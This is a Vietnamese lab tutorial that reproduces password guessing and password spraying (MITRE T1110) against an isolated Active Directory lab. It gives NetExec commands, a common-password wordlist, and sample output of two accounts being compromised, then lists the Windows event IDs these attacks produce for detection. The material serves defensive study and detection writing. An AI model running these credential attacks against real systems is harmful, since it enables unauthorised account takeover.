# Kịch bản tấn công chi tiết — T1110

Hướng dẫn tái hiện lại toàn bộ cuộc tấn công password guessing và password spraying trong lab.
Mọi lệnh tấn công chạy từ **Kali (192.168.48.50)**.

> ⚠️ Chỉ thực hiện trong lab cô lập do bạn sở hữu. Đây là tài liệu học tập.

---

## 0. Chuẩn bị

**Trên DC01** — tạo tài khoản thử và đặt chính sách khóa (PowerShell, quyền Domain Admin):

```powershell
$dn = (Get-ADDomain).DistinguishedName
New-ADOrganizationalUnit -Name "LAB-Users" -Path $dn

# alice, bob: mật khẩu mạnh (>=12 ký tự, 3/4 loại ký tự)
# carol, dave: CHUNG một mật khẩu yếu, ví dụ Winter2026!
$strong = Read-Host -AsSecureString "Mat khau manh"
$weak   = Read-Host -AsSecureString "Mat khau yeu (vd Winter2026!)"
$u = "OU=LAB-Users,$dn"
New-ADUser -Name "Alice Nguyen" -SamAccountName alice -Path $u -AccountPassword $strong -Enabled $true
New-ADUser -Name "Bob Tran"     -SamAccountName bob   -Path $u -AccountPassword $strong -Enabled $true
New-ADUser -Name "Carol Le"     -SamAccountName carol -Path $u -AccountPassword $weak   -Enabled $true
New-ADUser -Name "Dave Pham"    -SamAccountName dave  -Path $u -AccountPassword $weak   -Enabled $true

# Khóa sau 10 lần sai, cửa sổ 10 phút
Set-ADDefaultDomainPasswordPolicy -Identity lab.internal `
  -LockoutThreshold 10 -LockoutDuration 00:10:00 -LockoutObservationWindow 00:10:00
```

**Trên Kali** — cài công cụ:

```bash
sudo apt update && sudo apt install -y netexec   # NetExec (kế nhiệm CrackMapExec)
nxc --version
```

**Mở SMB vào trên máy đích** (nếu firewall đang chặn) — trên WS01, PowerShell Administrator:

```powershell
Enable-NetFirewallRule -Name "FPS-SMB-In-TCP-NoScope"
```

---

## 1. (Tùy chọn) Ghi baseline — "bình thường" trông thế nào

Trước khi tấn công, tạo vài hoạt động hợp lệ để so sánh: đăng nhập đúng và gõ nhầm mật khẩu
vài lần tại màn hình khóa của WS01. Người dùng gõ nhầm sẽ sinh **4625 Logon Type 2** từ chính
máy đó — khác hẳn tấn công từ xa (Logon Type 3, IP lạ).

---

## 2. Password Guessing (T1110.001)

Một tài khoản, thử nhiều mật khẩu. Nhắm vào WS01 qua SMB.

```bash
cat > /tmp/passwords.txt <<'EOF'
Password1
Welcome1
Summer2026
P@ssw0rd
Autumn2026
Company123
Letmein1
Qwerty123
Winter2025
Spring2026
EOF

nxc smb 192.168.48.101 -u alice -p /tmp/passwords.txt --no-bruteforce
```

- `-u alice -p <file>`: một user, nhiều mật khẩu — đây là **guessing**.
- `--no-bruteforce`: thử lần lượt từng dòng. **Không có cờ này**, NetExec thử mọi cặp
  user × mật khẩu (tích Descartes), dễ khóa tài khoản ngoài ý muốn.

**Kết quả mong đợi:** toàn bộ `[-]` (danh sách không chứa mật khẩu đúng của alice). Vì có 10
mật khẩu đúng bằng ngưỡng khóa, tài khoản có thể bị khóa ở lần cuối (sinh event **4740**) —
đúng bản chất của guessing dồn dập.

**Lưu ý thực tế:** trên Windows Server 2025 / Windows 11 24H2, bộ giới hạn tốc độ xác thực SMB
làm các lần sai bị trễ (~2 giây), nên nhiều lần thử có thể timeout trước khi hoàn tất và
**không sinh 4625** — đừng kết luận "không có gì" từ việc thiếu log.

---

## 3. Password Spraying (T1110.003)

Một mật khẩu phổ biến, thử trên nhiều tài khoản, giữ **dưới ngưỡng khóa**. Nhắm vào DC01.

```bash
cat > /tmp/users.txt <<'EOF'
alice
bob
carol
dave
it.admin
EOF

nxc smb 192.168.48.10 -u /tmp/users.txt -p 'Winter2026!' --continue-on-success
```

- `-u <file> -p 'Winter2026!'`: nhiều user, **một** mật khẩu — đây là **spraying**.
- `--continue-on-success`: không dừng khi gặp tài khoản đúng, thử hết danh sách.
- Mỗi tài khoản chỉ bị **1 lần sai** nên không ai bị khóa — đây là lý do spraying khó phát
  hiện hơn guessing.

**Kết quả mong đợi:**
```
SMB  192.168.48.10  445  DC01  [+] lab.internal\carol:Winter2026!
SMB  192.168.48.10  445  DC01  [+] lab.internal\dave:Winter2026!
```
→ `carol` và `dave` bị chiếm chỉ bằng một mật khẩu đoán được.

---

## 4. Telemetry sinh ra (để điều tra / viết detection)

| Event | Nơi ghi | Ý nghĩa |
|-------|---------|---------|
| 4625 | Máy đích + DC | Đăng nhập thất bại (có IP, LogonType, Status/SubStatus) |
| 4771 `0x18` | DC | Kerberos pre-auth sai mật khẩu |
| 4768 `0x6` | DC | Kerberos: tài khoản không tồn tại |
| 4776 | DC | Xác thực NTLM (0x0 = đúng, 0xc000006a = sai) — **không có trường IP** |
| 4624 Type 3 | Máy đích + DC | Đăng nhập mạng **thành công** — dấu hiệu bị chiếm |
| 4740 | DC | Tài khoản bị khóa (hay gặp khi guessing) |

Xem rule phát hiện ở [`detections/t1110-password-spraying.spl`](detections/t1110-password-spraying.spl)
và phần Detection trong [README](README.md).

---

## 5. Dọn dẹp sau lab

```powershell
# Mở khóa các tài khoản thử nếu bị khóa
Unlock-ADAccount -Identity alice
# (tùy chọn) xóa tài khoản thử khi không cần nữa
```

Trên Kali: `rm /tmp/passwords.txt /tmp/users.txt`.

---

## Ánh xạ MITRE ATT&CK

| Giai đoạn | Kỹ thuật |
|-----------|----------|
| Credential Access | **T1110.001** Brute Force: Password Guessing |
| Credential Access | **T1110.003** Brute Force: Password Spraying |
